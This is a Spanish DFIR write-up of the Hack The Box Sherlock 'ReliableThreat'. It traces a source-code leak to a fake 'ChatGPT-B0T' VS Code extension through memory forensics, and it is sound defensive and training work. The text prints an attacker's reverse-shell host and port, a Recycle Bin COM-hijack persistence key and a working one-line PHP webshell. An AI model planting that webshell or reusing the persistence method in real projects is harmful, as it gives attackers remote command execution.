# ReliableThreat: extensión maliciosa de VS Code

<p align="center">
  <img src="https://img.shields.io/badge/Platform-Hack%20The%20Box-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black" alt="Plataforma: Hack The Box">
  <img src="https://img.shields.io/badge/Difficulty-Medium-FFA500?style=for-the-badge" alt="Dificultad: Medium">
  <img src="https://img.shields.io/badge/Category-Memory%20Forensics-007EC6?style=for-the-badge" alt="Categoría: análisis de memoria">
  <img src="https://img.shields.io/badge/Focus-DFIR-E05D44?style=for-the-badge" alt="Enfoque: DFIR">
</p>

🌎 [English](README.md) | **Español**

Writeup del Sherlock **ReliableThreat** de Hack The Box (Blue Team / DFIR).

| | |
|---|---|
| **Plataforma** | Hack The Box, Sherlocks |
| **Dificultad** | Medium |
| **Estado** | Retirado |
| **Resuelto** | 28/12/2026 (11 de 11 preguntas) |
| **Evidencia** | Captura de memoria (`memdump.dmp`) e imagen de disco (`Users.ad1`) |
| **Entorno de análisis** | VM de Kali Linux |

> ⚠️ Este documento contiene todas las respuestas. Las direcciones maliciosas están desactivadas (`hxxp`, `[.]`), salvo en las respuestas y el código, donde aparecen tal como se encontraron.

## Resumen del caso

Se filtró el código fuente de una empresa. El principal sospechoso era un empleado, pero él negó estar involucrado y dijo que no había descargado programas externos.

La evidencia respalda otra explicación:

1. El VS Code del empleado tenía una extensión falsa, **ChatGPT-B0T**, que había sido publicada en la tienda oficial de Microsoft.
2. Funcionaba como un chatbot sencillo. Cuando el usuario escribía **`help`**, un código oculto abría una **reverse shell** hacia el atacante.
3. Después se ejecutó un `RuntimeBroker.exe` falso desde `C:\Users\Public`, que abrió una consola.
4. El atacante preparó la persistencia abusando de la **Papelera de reciclaje** y agregó una **webshell** a uno de los proyectos.

## Herramientas

| Herramienta | Uso |
|---|---|
| Volatility 3 | Procesos, líneas de comandos, archivos, SIDs y registro en memoria |
| `strings`, `grep` | Búsqueda de patrones en la captura de memoria |
| Wayback Machine | Copia archivada de la página de la extensión |

## Metodología

Empecé con dos hipótesis y dejé que decidiera la evidencia:

| Hipótesis | Qué esperaríamos ver |
|---|---|
| El empleado filtró el código | Acciones manuales, como copiar o subir archivos |
| El empleado fue una víctima | Un programa legítimo haciendo cosas que no debería |

---

## Análisis

### 1. Aplicación que inicia la cadena

**Por qué:** en una cadena de procesos importa quién inició a quién. `pstree` muestra esa relación.

```bash
vol -f memdump.dmp windows.pstree > pstree.txt
grep -A 30 "Code.exe" pstree.txt | less -S
```

![Cadena de procesos](img/01-process-chain.png)

```
Code.exe (8108)
└─ Code.exe (1612)
   └─ cmd.exe (4196)               02:32:35
      └─ RuntimeBroker (1224)      02:32:35
         └─ cmd.exe (9008)         02:35:37
```

**Respuesta:** `Code.exe` (Visual Studio Code)

Al `RuntimeBroker` real normalmente lo inicia `svchost.exe`, no una consola.

**Descartado:** otro `cmd.exe` venía de ConEmu, una terminal abierta desde el escritorio. `kape.exe` y `DumpIt.exe` son herramientas para recolectar evidencia, iniciadas segundos antes de la captura.

### 2. Archivo usado para el acceso inicial

**Por qué:** las líneas de comandos muestran cómo se inició cada proceso.

```bash
vol -f memdump.dmp windows.cmdline --pid 1612 4196 1224 9008
```

![Líneas de comandos](img/02-command-lines.png)

Una persona rara vez escribe `cmd.exe /d /s /c`. Es lo que usa **Node.js** cuando un código JavaScript ejecuta un comando, y las extensiones de VS Code están escritas en JavaScript. Por eso listé las extensiones:

```bash
vol -f memdump.dmp windows.filescan > filescan.txt
grep -ioE "extensions.[a-z0-9_-]+\.[a-z0-9_.-]+" filescan.txt | sort | uniq -c
```

Una desentonaba: un autor que parece un apodo hacker, una marca famosa con "bot" escrito con un cero, y la versión `0.0.1`.

![Archivos de la extensión maliciosa](img/03-malicious-extension.png)

**Respuesta:** `C:\Users\User2\.vscode\extensions\0xs1rx58d3v.chatgpt-b0t-0.0.1\extension.js`

### 3. Texto del usuario que activa el código

**Por qué:** el nombre solo la hacía sospechosa. La prueba tenía que estar en el código, así que lo extraje de la memoria.

```bash
vol -f memdump.dmp -o dumps windows.dumpfiles --virtaddr 0x850cd2e704f0
strings dumps/*extension.js* | less
```

Volatility mostró `Error dumping file`, pero el archivo extraído igual contenía el código hasta su bloque final, `module.exports`.

![Código ofuscado](img/04-obfuscated-code.png)

La mayor parte del código da respuestas fijas a palabras como `python` o `java`. El bloque de `help` contiene además código **ofuscado**.

**Respuesta:** `help`

También hay evidencia de que ese bloque se ejecutó. La extensión mostró este mensaje, y en el código recuperado su texto está justo después del bloque ofuscado:

![Mensaje que mostró la extensión](img/05-help-triggered.png)

### 4. Host y puerto de la reverse shell

**Por qué:** la ofuscación corta y mezcla los textos, pero los pedazos siguen ahí. Los leí sin ejecutar el código.

| Pedazos | Unidos |
|---|---|
| `child_proc` + `ess` | `child_process` |
| `6.tcp.eu.n` + `grok.io` | `6.tcp.eu.ngrok.io` |

El puerto estaba escondido en una cuenta dentro de `connect`:

```bash
echo $((0x1fd*-0xb+-0x11d5+0x687f))
# 16587
```

**Respuesta:** `6.tcp.eu.ngrok.io:16587`

El código se conecta a ese servidor, ejecuta lo que recibe y devuelve el resultado. La ruta de `RuntimeBroker.exe` no está en el código, y el comando que lo inició termina con un salto de línea. Los dos detalles sugieren que el atacante **lo escribió por la reverse shell**.

ngrok es un servicio legítimo de túneles. Le permite a un atacante recibir conexiones sin mostrar su propia IP.

### 5. Nombre visible del desarrollador

```bash
vol -f memdump.dmp -o dumps windows.dumpfiles --virtaddr 0x850cd16d92b0
strings dumps/*package.json* | grep -iE "publisher|displayName|timestamp"
```

![Datos del autor](img/06-publisher.png)

**Respuesta:** `0xS1rx58.D3V`. El campo `publisher` es el identificador interno, y `publisherDisplayName` es el nombre que ven los usuarios.

### 6. Fecha de publicación

**Por qué:** la fecha no apareció en los textos de la memoria que busqué. La extensión había sido eliminada de la tienda, y la pista de HTB apuntaba a **Wayback Machine**, que tiene una copia del 29/07/2024.

![Página archivada de la tienda](img/07-marketplace-archive.png)

La fecha no cargaba en la página, pero estaba en su código fuente:

![Fecha de publicación](img/08-release-date.png)

**Respuesta:** `2024-07-23 00:41:19` UTC

La página también muestra varias señales de alerta: 5 instalaciones, ninguna reseña, sin logo y una descripción casi vacía.

### 7. SID del usuario comprometido

**Por qué:** cada proceso lleva el SID del usuario que lo ejecutó, así que consulté el proceso del propio malware.

```bash
vol -f memdump.dmp windows.getsids --pid 1224 | grep "S-1-5-21"
```

![SID del usuario](img/09-sid.png)

**Respuesta:** `S-1-5-21-1998887770-13753423-1649717590-1001` (`User2`)

### 8. Ejecutable sospechoso

**Respuesta:** `C:\Users\Public\RuntimeBroker.exe`

Aparece en las líneas de comandos de la pregunta 2. El archivo real está en `C:\Windows\System32`.

### 9 y 10. Persistencia

**Por qué:** la pregunta describe un componente legítimo que dispara el proceso malicioso, lo que sugiere **COM hijacking**. La Papelera de reciclaje es un componente COM con un identificador fijo (CLSID).

`printkey` no pudo leer la clave en ningún archivo del registro, ni siquiera en `SOFTWARE`, donde normalmente existe. Eso apuntaba a una limitación de la captura y no a una ausencia, así que busqué en el texto crudo:

```bash
(strings memdump.dmp; strings -el memdump.dmp) | grep -F -B 12 -A 12 '{645FF040-5081-101B-9F08-00AA002F954E}\shell'
```

![Persistencia en la Papelera de reciclaje](img/10-recycle-bin.png)

- **Componente:** `Recycle Bin` (Papelera de reciclaje)
- **Técnica:** `T1546.015`

Con ese cambio, al abrir la Papelera se descargaría `tmp.exe` y se ejecutaría.

Esperaba que apuntara a `RuntimeBroker.exe`, pero usa **otro archivo y otro dominio**. El texto cercano es típico de programas compilados con MinGW, así que estas cadenas probablemente pertenezcan a un ejecutable que crea la entrada en el registro.

### 11. Código agregado al proyecto

**Por qué:** no conocía el código, pero el formato de la respuesta mostraba su **forma**. El `$` sugería PHP, y la víctima tenía instaladas extensiones de PHP.

```bash
(strings memdump.dmp; strings -el memdump.dmp) | grep -oE '\$\w{5} = \S{12} \S{4} \S{8};' | sort | uniq -c | sort -nr
```

![Webshell](img/11-webshell.png)

**Respuesta:**

```php
$testc = $_GET['s1']; echo `$testc`;
```

Es una **webshell**. En PHP, las comillas invertidas ejecutan un comando del sistema, así que cualquiera que abriera la página con `?s1=<comando>` podría ejecutar comandos en el servidor.

---

## Línea de tiempo (UTC)

| Fecha y hora | Evento | Fuente |
|---|---|---|
| 2024-07-23 00:41:19 | Publicación de la extensión | Tienda (Wayback Machine) |
| 2024-07-23 02:28:58 | Se abre VS Code | Memoria (`pstree`) |
| 2024-07-23 02:32:35 | Se ejecuta el `RuntimeBroker.exe` falso | Memoria (`pstree`) |
| 2024-07-23 02:33:49 | Captura de la memoria (hora del sistema) | Memoria (`windows.info`) |
| 2024-07-23 02:35:37 | `RuntimeBroker.exe` abre `cmd.exe` | Memoria (`pstree`) |

El último evento es posterior a la hora del sistema de la captura porque el equipo sigue funcionando mientras se copia su memoria.

## Indicadores de compromiso (IoCs)

| Tipo | Valor |
|---|---|
| Extensión de VS Code | `0xS1rx58D3V.ChatGPT-B0T` (versión 0.0.1) |
| C2 | `6.tcp.eu.ngrok[.]io:16587` |
| URL | `hxxp://s1rx[.]xyz/tmp.exe` |
| Archivo | `C:\Users\Public\RuntimeBroker.exe` |
| Archivo | `C:\Windows\Temp\tmp.exe` |
| Registro | `SOFTWARE\Classes\CLSID\{645FF040-5081-101B-9F08-00AA002F954E}\shell\open\command` |
| Webshell | ``$testc = $_GET['s1']; echo `$testc`;`` |

ngrok es un servicio compartido, así que bloquear todo el dominio podría afectar usos legítimos.

## MITRE ATT&CK

| Técnica | ID | Evidencia |
|---|---|---|
| Software Extensions: IDE Extensions | T1176.002 | Extensión maliciosa de VS Code |
| Command and Scripting Interpreter: JavaScript | T1059.007 | Código de `extension.js` |
| Obfuscated Files or Information | T1027 | Bloque ofuscado dentro de `help` |
| Masquerading: Match Legitimate Resource Name or Location | T1036.005 | `RuntimeBroker.exe` falso |
| Event Triggered Execution: Component Object Model Hijacking | T1546.015 | Papelera de reciclaje |
| Server Software Component: Web Shell | T1505.003 | Código PHP agregado a un proyecto |

## Conclusiones

1. **La evidencia respalda la versión del empleado.** La entrada fue una extensión de una tienda oficial, y el código malicioso estaba oculto.
2. **El atacante tuvo acceso remoto al equipo** donde estaban los proyectos, lo que es una explicación posible de la filtración.
3. **El riesgo va más allá de este equipo.** Si el proyecto modificado se publicó, la webshell podría dar acceso al servidor.

### Limitaciones

- **No encontré la exfiltración en sí.** La evidencia muestra el acceso remoto, no el momento en que se copió el código.
- **No abrí la imagen de disco** (`Users.ad1`). Todo el análisis se hizo desde la memoria.
- **No identifiqué** qué archivo del proyecto contiene la webshell ni qué ejecutable contiene las cadenas de la Papelera.
- **Las cadenas muestran cómo funciona la persistencia**, pero no pude leer la clave del registro para confirmar que estuviera activa.
- **Dos fechas se contradicen.** Los metadatos de la extensión dicen que se instaló el 2024-07-22 a las 15:56:02, casi nueve horas antes de su publicación. Puede que el reloj de la víctima estuviera mal en ese momento, o que la extensión se haya publicado más de una vez. Me basé en la fecha de Microsoft y dejé la instalación fuera de la línea de tiempo.

### Recomendaciones

- Aislar y reinstalar el equipo, y revocar las credenciales, los tokens y las claves SSH guardadas en él.
- Revisar los cambios recientes en **todos** los proyectos, no solo en el afectado, y comprobar si la webshell llegó a producción.
- Permitir solo extensiones de VS Code aprobadas.
- Antes de instalar una extensión, revisar su autor, sus instalaciones y sus reseñas.
- Generar una alerta cuando `Code.exe` inicie `cmd.exe` y este inicie un ejecutable de `C:\Users\Public`.

## Lecciones aprendidas

- **Que esté en una tienda oficial no garantiza que sea seguro.**
- **Un programa legítimo puede ser la puerta de entrada.** La pista importante era qué inició VS Code, no VS Code en sí.
- **Antes de creerle a un resultado vacío, conviene buscar algo que tiene que existir.** Así supe que el registro no se podía leer.
- **Una hora vale tanto como el reloj que la registró.**
- **Cuando no se conoce un dato, se busca su forma.** Así apareció la webshell.

![Sherlock resuelto](img/12-solved.png)
